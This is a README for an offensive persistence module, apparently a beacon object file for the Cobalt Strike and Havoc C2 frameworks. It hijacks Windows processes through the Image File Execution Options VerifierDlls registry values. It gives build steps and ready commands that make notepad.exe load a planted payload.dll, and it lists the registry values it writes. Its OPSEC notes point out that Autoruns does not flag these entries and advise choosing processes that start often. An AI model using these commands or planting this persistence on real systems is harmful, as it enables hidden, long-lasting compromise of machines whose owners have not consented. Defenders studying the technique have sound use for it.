# persistence-verifierdll

Creates or removes Image File Execution Options (IFEO) VerifierDlls persistence.

MITRE ATT&CK: T1546.012 — Image File Execution Options Injection

## Build

Requires `x86_64-w64-mingw32-gcc`.

```bash
make
```

Produces `verifierdll.o`.

## Usage

```text
inline-execute /path/to/verifierdll.o <action> <target_process> [dll_path]
```

| Argument | Type | Required | Description |
|---|---|---|---|
| `action` | int | yes | `0` = create, `1` = remove |
| `target_process` | wide string | yes | Process name to hijack (e.g., `notepad.exe`) |
| `dll_path` | wide string | create only | Full path to the verifier DLL |

### Cobalt Strike

```text
# Create VerifierDlls persistence
inline-execute /path/to/verifierdll.o 0 notepad.exe C:\ProgramData\payload.dll

# Remove VerifierDlls persistence
inline-execute /path/to/verifierdll.o 1 notepad.exe
```

### Havoc

```text
# Create VerifierDlls persistence
inline-execute /path/to/verifierdll.o 0 notepad.exe C:\ProgramData\payload.dll

# Remove VerifierDlls persistence
inline-execute /path/to/verifierdll.o 1 notepad.exe
```

## How It Works

When `GlobalFlag` is set to `0x100` (FLG_APPLICATION_VERIFIER) under an IFEO
key, Windows loads the DLL specified in `VerifierDlls` into the target process
every time it starts.

Registry path:
```
HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\<target>
    GlobalFlag   = 0x100  (REG_DWORD)
    VerifierDlls = <path> (REG_SZ)
```

## OPSEC Notes

- **Requires admin**: write access to HKLM is needed.
- **Autoruns blind spot**: Sysinternals Autoruns does not flag VerifierDlls
  entries, making this persistence mechanism harder to detect through standard
  triage. Confirmed by SpecterOps research.
- The remove action deletes both values and attempts to remove the IFEO subkey
  if it is empty; if the key has other values or subkeys, it is left in place.
- Choose a target process that runs frequently (e.g., `notepad.exe`,
  `mmc.exe`) for reliable triggering.
